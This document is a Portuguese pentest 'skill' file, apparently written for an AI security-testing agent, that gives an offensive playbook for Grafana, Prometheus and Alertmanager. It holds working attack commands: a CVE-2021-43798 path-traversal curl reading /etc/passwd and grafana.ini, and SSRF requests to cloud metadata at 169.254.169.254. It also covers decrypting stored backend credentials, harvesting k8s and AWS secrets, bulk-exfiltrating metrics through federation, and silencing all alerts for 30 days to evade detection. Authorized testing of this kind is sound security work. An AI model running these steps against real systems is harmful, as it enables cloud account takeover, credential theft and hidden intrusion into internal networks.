---
name: grafana-prometheus
description: Teste de segurança de Grafana, Prometheus, Alertmanager e exporters — convertendo observabilidade exposta em SSRF, roubo de credencial, RCE e movimento lateral para dentro da rede interna
license: Apache-2.0
metadata:
  author: anubis
  category: appsec
  origin: strix-agents/technologies/grafana_prometheus.md
---

# Grafana & Prometheus (Observability Stack)

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Teste de segurança de Grafana, Prometheus, Alertmanager e exporters — convertendo observabilidade exposta em SSRF, roubo de credencial, RCE e movimento lateral para dentro da rede interna

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox Kali ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Stacks de observabilidade (Grafana + Prometheus + Alertmanager + Loki/Tempo/Jaeger + exporters) estão entre os pivôs de maior valor numa rede. Ficam cronicamente expostas (300k+ instâncias Grafana viradas para a internet no Shodan), rodam com autenticação fraca ou nenhuma, guardam credenciais em texto claro para todo backend que tocam e ocupam uma posição de rede que alcança serviços internos e metadata de cloud. Trate um endpoint de observabilidade alcançável não como o finding, mas como o **ponto de entrada**: o objetivo é pivotar de "o monitoramento está exposto" para roubo de credencial de data source, SSRF para dentro da rede interna, comprometimento de chave de cloud, RCE e tomada de cluster/host.

### Superfície de ataque

**Grafana** (padrão `:3000`)
- Web UI + REST API (`/api/*`), login, gestão de org/usuário, snapshots
- Data sources: detalhes de conexão e credenciais armazenados para Prometheus, Loki, Tempo, MySQL/Postgres, Elasticsearch, InfluxDB, CloudWatch, Azure Monitor etc.
- **Proxy** de data source (`/api/datasources/proxy/...`, `/api/ds/query`) — cliente HTTP do lado servidor → primitiva de SSRF
- Plugins (incl. Image Renderer, Infinity) — superfície extra de SSRF/RCE
- Alerting → contact points/webhooks (HTTP de saída, outro vetor de SSRF)

**Prometheus** (padrão `:9090`)
- Query API (`/api/v1/query`, `/graph`), endpoints de config/target/status, federação, API de admin/lifecycle

**Alertmanager** (padrão `:9093`)
- API de alert/silence (`/api/v2/*`), config com credenciais de receiver

**Exporters / adjacentes** — node_exporter (`:9100`), cAdvisor/kubelet (`:4194`/`:10250`), kube-state-metrics (`:8080`), Pushgateway (`:9091`), Loki (`:3100`), Tempo, Jaeger UI (`:16686`), Thanos/Cortex/Mimir/VictoriaMetrics

### Reconhecimento

**Fingerprint e versão** (a versão define quais CVEs se aplicam)
```
GET /api/health                     # Grafana: {"version":"...","commit":"..."}
GET /api/frontend/settings          # buildInfo, enabled auth, datasource types
GET /login                          # Grafana login page / footer version
GET /api/v1/status/buildinfo        # Prometheus version
GET /metrics                        # any exporter → prometheus/node/go_* series
```

**Postura de auth — sempre teste sem autenticação primeiro**
```
GET /api/datasources                # Grafana: 200 = anon/viewer has admin-ish read
GET /?orgId=1                        # anonymous access enabled? lands on dashboards
GET /api/v1/targets                  # Prometheus: 200 = no auth
GET /api/v2/status                   # Alertmanager: 200 = no auth
```

**Pontos de entrada de credencial**
- Credenciais padrão do Grafana `admin:admin` (o prompt de troca no primeiro login tem um botão **Skip** — cerca de 1 em 5 instâncias viradas para a internet ainda aceitam)
- Acesso anônimo à org (`auth.anonymous`), sign-up aberto, roles guest/viewer
- API keys / tokens de service account do Grafana vazados (`Authorization: Bearer glsa_...` / `eyJ...`) em bundles JS, git, logs de CI

### Vulnerabilidades-chave e CVEs

#### CVE-2021-43798 — path traversal pré-auth no Grafana (leitura arbitrária de arquivo)
Grafana 8.0.0-beta1 → 8.3.0. Directory traversal pela rota estática de plugin lê qualquer arquivo que o processo consiga, **sem exigir autenticação**. Toda instalação traz plugins pré-instalados, então o caminho sempre existe.
```
curl --path-as-is 'http://host:3000/public/plugins/mysql/../../../../../../../../etc/passwd'
# other plugin ids that always exist: prometheus, graph, text, alertlist, table-old
```
Leituras de alto valor:
- `/etc/grafana/grafana.ini` e `conf/defaults.ini` → `secret_key`, senha de admin, credenciais SMTP/LDAP
- `/var/lib/grafana/grafana.db` (SQLite) → `data_source.secure_json_data` (criptografado em AES com `secret_key` → decifre para recuperar senhas/tokens de backend), tokens de sessão, hashes de API key
- `/proc/self/environ`, arquivos de credencial de cloud (`~/.aws/credentials`, token de SA do k8s em `/var/run/secrets/kubernetes.io/serviceaccount/token`)

#### CVE-2024-9264 — RCE + LFI via SQL Expressions no Grafana (DuckDB)
Grafana **v11.0.0–11.2.x** (10.x não afetado). O recurso experimental SQL Expressions passa input do usuário para o CLI `duckdb` sem sanitização suficiente → command injection + leitura arbitrária de arquivo. Habilitado por padrão para a API (bug de feature-flag); explorável **apenas se o binário `duckdb` estiver no `$PATH` do Grafana** (não vem por padrão). Qualquer usuário com **Viewer ou superior** consegue explorar. CVSS 9.4.
- Sonda: o `duckdb` está presente? Tente o caminho de query de SQL Expressions; LFI via funções no estilo `read_csv`/`read_blob`, command injection pela mecânica de shell/`install`/`load` de extensão do DuckDB.
- Mitigação que você vai encontrar: remover `duckdb` do PATH.

#### CVE-2025-4123 — cadeia de open redirect + XSS armazenado → SSRF no Grafana
Traversal com codificação dupla (`..%2f`) no caminho do cliente/`/redirect` encaminha a vítima para uma origem do atacante que serve um manifest de plugin malicioso → o JS executa na origem confiável do grafana (XSS armazenado). Se o plugin **Image Renderer** estiver presente, escale para SSRF de leitura completa:
```
POST /api/render?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```
Nenhuma credencial necessária quando o acesso anônimo está ligado (comum em demo/lab).

#### CVE-2021-39226 / CVE-2024-1313 — bypass de auth em snapshot do Grafana
Visualização sem autenticação (e, com `public_mode`, exclusão) do snapshot de menor chave via `/api/snapshots/:key` e `/dashboard/snapshot/:key`; o CVE-2024-1313 permite que um usuário de *outra org* exclua snapshots pela view key. Percorra IDs de snapshot para colher dados de dashboard / valores de query vazados.

#### Prometheus / Alertmanager — a exposição é a vulnerabilidade (sem auth por padrão)
Prometheus e Alertmanager vêm **sem autenticação**; a documentação diz explicitamente para não expô-los. Raramente há CVE — a alcançabilidade em si é o finding, e o retorno é recon + vazamento de credencial + pivoting (abaixo).

### Pivotando: observabilidade → comprometimento mais profundo

Este é o valor central. Encadeie cada exposição em algo que importe. Sempre articule o pivô no finding, não apenas o endpoint exposto.

#### 1. Proxy de data source do Grafana → SSRF de leitura completa (rede interna + metadata de cloud)
O Grafana OSS traz um **validador de URL no-op** e um **`data_source_proxy_whitelist` vazio** (vazio = permite tudo). O proxy resolve o caminho proxiado contra a **base URL configurada na data source selecionada**, então para alcançar um host arbitrário você precisa primeiro criar (ou editar) uma data source cuja URL seja o alvo interno/de metadata — isso exige permissão de escrita em data source (Editor/Admin, ou qualquer role com `datasources:create`/`:write`). Reutilizar o id de uma data source Prometheus comum e anexar um caminho de metadata apenas atinge o Prometheus, não o serviço de metadata — não reporte isso como SSRF. Uma vez que a data source aponta para o alvo, o proxy emite a requisição no lado servidor e devolve o **corpo completo da resposta**.
```
# Step 1: create/edit a data source with an attacker-chosen base URL, e.g.
POST /api/datasources  {"name":"x","type":"prometheus","access":"proxy",
                        "url":"http://169.254.169.254"}       # returns the new <id>
# Step 2: relay through THAT data source's id (path appended to its base URL):
GET /api/datasources/proxy/<id>/latest/meta-data/iam/security-credentials/<role>   # AWS IMDSv1
# GCP: base url http://metadata.google.internal + header Metadata-Flavor: Google
#      → /computeMetadata/v1/instance/service-accounts/default/token
# Internal APIs, k8s API server, admin panels, other cloud services (one DS per host)
```
Pivô: credenciais de metadata → conta de cloud; leitura de API interna → dados; mapeamento de rede → próximo alvo. Teste também o **contact-point/webhook de alerting** (URL de saída controlada pelo atacante) e SSRF de plugins (ex.: Infinity CVE-2025-8341) como vetores independentes. O **Image Renderer** também é vetor de SSRF, mas não por um proxy de URL arbitrária: ele renderiza rotas de render de dashboard/panel do Grafana (`/render/d-solo/...`), então o SSRF surge quando uma requisição de render é coagida a buscar uma URL interna (ex.: encadeada com CVE-2025-4123), não a partir de um parâmetro `?url=`.

#### 2. Admin do Grafana → colher toda credencial de backend
Depois de autenticar (credenciais padrão, anon-admin, token vazado ou após CVE-2021-43798):
```
GET /api/datasources          # host, port, db, user for 5–15 backends
GET /api/admin/settings        # SMTP, LDAP bind, OAuth secrets, DB DSN (grafana.ini runtime)
```
O Grafana armazena senhas/tokens de backend criptografados (`secureJsonData`) — a API não os devolve, mas você pode (a) usar o proxy de data source para **consultar o backend diretamente através do Grafana** (sem precisar do plaintext), ou (b) decifrar o `secure_json_data` do `grafana.db` com o `secret_key` vazado (do grafana.ini) offline. Cada credencial recuperada (Postgres, MySQL, Elasticsearch, chaves CloudWatch/Azure) é um novo pivô para dentro daquele sistema.

#### 3. Config/targets do Prometheus → credenciais de scrape vazadas + inventário
```
GET /api/v1/status/config      # loaded prometheus.yml
GET /api/v1/targets            # every scrape target + discovery metadata labels
```
O Prometheus renderiza campos do tipo secret (`basic_auth.password`, `authorization.credentials`, bearer tokens, client secrets de OAuth — inclusive dentro de `remote_write`/`remote_read`) como `<secret>` na resposta de config, então **não** reporte esses como vazados a menos que o valor real apareça. O que vaza de fato: **usernames** (`basic_auth.username`) e — criticamente — **credenciais embutidas nas URLs de target/endpoint** (`https://user:pass@host/...`), que *não* são mascaradas. Blocos `remote_write`/`remote_read` ainda revelam endpoints internos de backend (hosts Grafana Cloud/Cortex/Mimir/Thanos) e usernames mesmo com os secrets redigidos. `kubernetes_sd_configs` e SD de cloud expõem DNS interno e podem expor credenciais por campos de URL. Listas de target + labels `__meta_*`/`__address__` = um mapa gratuito da rede interna (hostnames, portas, namespaces k8s, IDs de instância de cloud).

#### 4. PromQL / métricas → topologia interna, versões → mira em CVE conhecido
Métricas são uma mina de ouro de recon. Consulte sem auth:
```
GET /api/v1/query?query=up                          # every monitored service (host:port)
GET /api/v1/query?query=node_uname_info             # kernel/OS/host
GET /api/v1/query?query=node_dmi_info               # cloud provider / hardware
GET /api/v1/query?query=node_network_info           # interfaces, internal IPs/MACs
GET /api/v1/query?query=kube_pod_info               # pods, namespaces, node IPs (KSM)
GET /api/v1/query?query=kube_node_info              # node hostnames, kubelet/kubeproxy versions
GET /api/v1/query?query={__name__=~"..._build_info"} # exact component versions
GET /api/v1/label/__name__/values                   # enumerate all metric names → app inventory
GET /federate?match[]={__name__=~".%2b"}             # bulk-exfil series via federation
```
Pivô: versões exatas (`*_build_info`, `kube_node_info`) → mapeie para CVEs e ataque os componentes vulneráveis; `up`/`kube_pod_info` → lista de alvos de serviços internos normalmente invisíveis de fora. cAdvisor/kubelet e kube-state-metrics revelam imagens de container, args, labels (às vezes secrets em labels derivadas de env) e o layout completo do cluster.

#### 5. Alertmanager → roubo de credencial, SSRF e supressão de alerta (anti-forense)
```
GET /api/v2/status             # config (receiver creds often masked, structure/routes leak)
POST /api/v2/silences          # unauth in default deploys → silence ALL alerts
```
- A config de receiver (`alertmanager.yml`) guarda **em texto claro** URLs de webhook do Slack, routing keys do PagerDuty, senhas SMTP, chaves OpsGenie/VictorOps — roube via leitura de arquivo (estilo CVE-2021-43798) ou acesso à config; reutilize para forjar alertas / engenharia social sobre o on-call.
- Receivers de webhook = SSRF: se você consegue influenciar a URL do receiver, aponte-a para endpoints internos.
- Abuso de silence: `POST /api/v2/silences` com matcher `alertname=~".+"` por 30d suprime o alerting de segurança/ops enquanto você opera — cite isso como impacto de **detection-evasion**.

#### 6. Backends de logs/traces (Loki, Tempo, Jaeger) → segredos em trânsito
Loki exposto (`/loki/api/v1/query_range`), Tempo e Jaeger UI (`:16686`) frequentemente contêm **corpos de requisição, headers, tokens, session cookies, SQL e stack traces** capturados de tráfego real. Consulte-os por `authorization`, `password`, `token`, `set-cookie`, PII. Um único bearer token ou session cookie logado é account/service takeover direto.

### Metodologia de teste

1. **Descubra** portas/serviços da stack (`:3000/:9090/:9093/:9100/:3100/:16686`, `/metrics`, `/api/health`).
2. **Faça fingerprint das versões** → selecione os CVEs aplicáveis (43798, 9264, 4123, 39226/1313, Infinity 8341).
3. **Matriz de auth** — sem auth vs anônimo vs viewer vs credenciais padrão vs token vazado, por componente.
4. **Pivô de recon** — puxe config/targets do Prometheus + inventário PromQL; enumere `/api/datasources` do Grafana.
5. **Pivô de SSRF** — proxy de data source / render / webhook → serviços internos + `169.254.169.254`.
6. **Pivô de credencial** — leitura de arquivo (43798) → `secret_key` → decifrar `grafana.db`; credenciais de scrape/remote_write/receiver; depois reutilize contra cada backend.
7. **Aprofunde** — RCE (9264 se `duckdb` presente), conta de cloud via metadata, token de SA do k8s, acesso a banco; demonstre impacto real.

### Validação

- SSRF: mostre o **corpo completo** de uma URL só interna (credenciais de metadata, JSON de API interna) retornado pelo Grafana — não apenas um sinal cego/de tempo.
- Roubo de credencial: mostre o segredo vazado E comprove o reuso (autentique no backend / na cloud), ou explique claramente o caminho de reuso.
- Leitura de arquivo (43798): devolva o conteúdo de `/etc/passwd` ou `grafana.ini` com `--path-as-is`; anote a versão afetada.
- RCE (9264): confirme primeiro o `duckdb` no PATH; demonstre execução de comando ou leitura de arquivo; anote a versão 11.x.
- Recon: para exposição de Prometheus/Alertmanager, junte o endpoint aberto ao dado sensível concreto recuperado (credenciais vazadas, inventário interno) para que o finding mostre impacto, não só "está alcançável".

### Falsos positivos / reduzir severidade

- Endpoint alcançável apenas de localhost / do mesmo segmento confiável por design, atrás de um reverse proxy com autenticação (teste pelo ingress real).
- Grafana Enterprise (validador de URL real) ou OSS com `data_source_proxy_whitelist` configurado → SSRF bloqueado.
- CVE-2024-9264 **sem `duckdb` no PATH** → não explorável (não reporte como RCE).
- Versões com patch (Grafana ≥ a release corrigida de cada CVE; confira `/api/health`).
- **Instâncias de demo/sandbox com dados sintéticos** — reduza a severidade conforme a orientação de demo-data; monitoramento exposto de um alvo descartável tem impacto baixo.
- Métricas genuinamente públicas/não sensíveis (ex.: uma status page intencionalmente pública).

### Impacto

- Comprometimento de conta de cloud (credenciais de metadata via SSRF), acesso de leitura à rede interna e mapeamento de rede.
- Roubo de toda credencial de backend que Grafana/Prometheus/Alertmanager tocam → movimento lateral para bancos, Elasticsearch, APIs de cloud.
- RCE no host do Grafana (CVE-2024-9264) e leitura arbitrária de arquivo (CVE-2021-43798).
- Recon de cluster Kubernetes → token de SA / exposição de kubelet → comprometimento do cluster.
- Supressão de alerta para evasão de detecção; exposição de segredo/PII via logs e traces.

### Dicas de campo

1. Sempre faça fingerprint da versão primeiro (`/api/health`, `/api/v1/status/buildinfo`) — é o que decide RCE vs leitura vs recon.
2. O dashboard exposto nunca é o finding; o pivô é. Encadeie até credenciais de metadata, credenciais de backend ou RCE antes de reportar.
3. O mascaramento `<secret>` do Prometheus é incompleto — cace usernames e **credenciais embutidas em URL** em `/api/v1/status/config` e `remote_write`.
4. O Grafana consegue consultar os próprios backends para você via proxy de data source — você não precisa da senha em texto claro para exfiltrar dados.
5. As métricas `*_build_info` e `kube_node_info` entregam as versões exatas dos componentes — converta-as direto em alvos de CVE.
6. Combine com as skills `ssrf`, `information_disclosure`, `kubernetes`, `aws`/`gcp` e `authentication_jwt`; use templates `nuclei` (`grafana-*`, `prometheus-*`) para triagem rápida.
7. Em k8s, um Prometheus/KSM exposto muitas vezes revela a topologia inteira do cluster e as versões de imagem com zero auth — priorize como multiplicador de recon.

### Resumo

Grafana e Prometheus são motores de pivô, não endpoints. O Grafana guarda credenciais recuperáveis em texto claro para todo backend, proxiou requisições arbitrárias do lado servidor por padrão (SSRF → metadata de cloud), lê arquivos arbitrários (CVE-2021-43798) e chega a RCE (CVE-2024-9264). Prometheus/Alertmanager expõem inventário interno, versões e credenciais de scrape/receiver sem auth. Trate qualquer serviço de observabilidade alcançável como ponto de lançamento para a rede interna, a conta de cloud, os bancos e o cluster — e comprove o pivô.

## Evidência a capturar
- Trecho de código/configuração vulnerável com caminho e linha,
- Fluxo do input controlável até o sink,
- Requisição de validação dinâmica quando o alvo estiver acessível.

## Saída esperada
Findings de código com severidade, CVSS, CWE/OWASP, patch sugerido e evidência vinculada.
